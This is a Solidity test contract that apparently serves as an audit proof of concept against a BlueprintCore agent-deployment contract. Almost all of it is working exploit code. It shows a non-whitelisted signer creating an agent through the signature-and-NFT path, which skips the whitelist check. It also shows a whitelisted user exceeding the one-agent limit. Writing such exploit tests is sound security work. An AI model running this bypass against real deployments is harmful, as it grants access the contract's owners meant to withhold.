// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L15_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker;
    address victim;
    string prop = "cHJvcG9zYWw=";
    string url = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        attacker = vm.addr(0xA11CE);
        victim = vm.addr(0xB0B);

        setupNftAndWhitelist();
        victimFirstAgent();
        nonWhitelistedSigBypass();
        victimSecondAgentBypassesLimit();
    }

    function setupNftAndWhitelist() internal {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);
        nft.mint(victim, 1);
    }

    function victimFirstAgent() internal {
        vm.prank(victim);
        blueprint.createAgentWithWhitelistUsers(projectId, prop, dummyAddress, url, 1);
        assertTrue(blueprint.getLatestDeploymentRequestID(victim) != 0, "victim setup failed");
    }

    function nonWhitelistedSigBypass() internal {
        // attacker is NOT whitelisted, but owns an NFT and signs a deployment digest
        nft.mint(attacker, 2);
        bytes32 pid = keccak256("attacker-project");
        (bytes memory sig, address signer) = generateSignature(pid, prop, url);
        assertEq(signer, attacker, "signer mismatch");

        // relayer submits the signature path: no whitelist check on signerAddr
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithSigWithNFT, (pid, prop, dummyAddress, url, sig, uint256(2))
        );
        bool ok = _bypass("nonWhitelistedCreatesAgentViaSigNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed: non-whitelisted signer could not create agent");

        // assert the forbidden effect: agent (deployment request) created for non-whitelisted signer
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != 0, "no deployment request created for attacker");
        assertEq(
            uint8(blueprint.requestDeploymentStatus(reqId).status),
            uint8(BlueprintCore.Status.Issued),
            "agent request not issued"
        );
        assertEq(
            uint8(blueprint.whitelistUsers(attacker)),
            uint8(BlueprintCore.Status.Init),
            "attacker unexpectedly whitelisted"
        );
    }

    function victimSecondAgentBypassesLimit() internal {
        // whitelisted victim already used their one allowed agent; same sig path skips the limit
        bytes32 before = blueprint.getLatestDeploymentRequestID(victim);
        nft.mint(victim, 3);
        bytes32 pid2 = keccak256("victim-second-project");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid2, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.startPrank(victim);
        blueprint.createAgentWithSigWithNFT(pid2, prop, dummyAddress, url, sig, uint256(3));
        vm.stopPrank();

        assertTrue(
            blueprint.getLatestDeploymentRequestID(victim) != before,
            "one-agent-per-whitelisted-user limit was not bypassed"
        );
    }
}
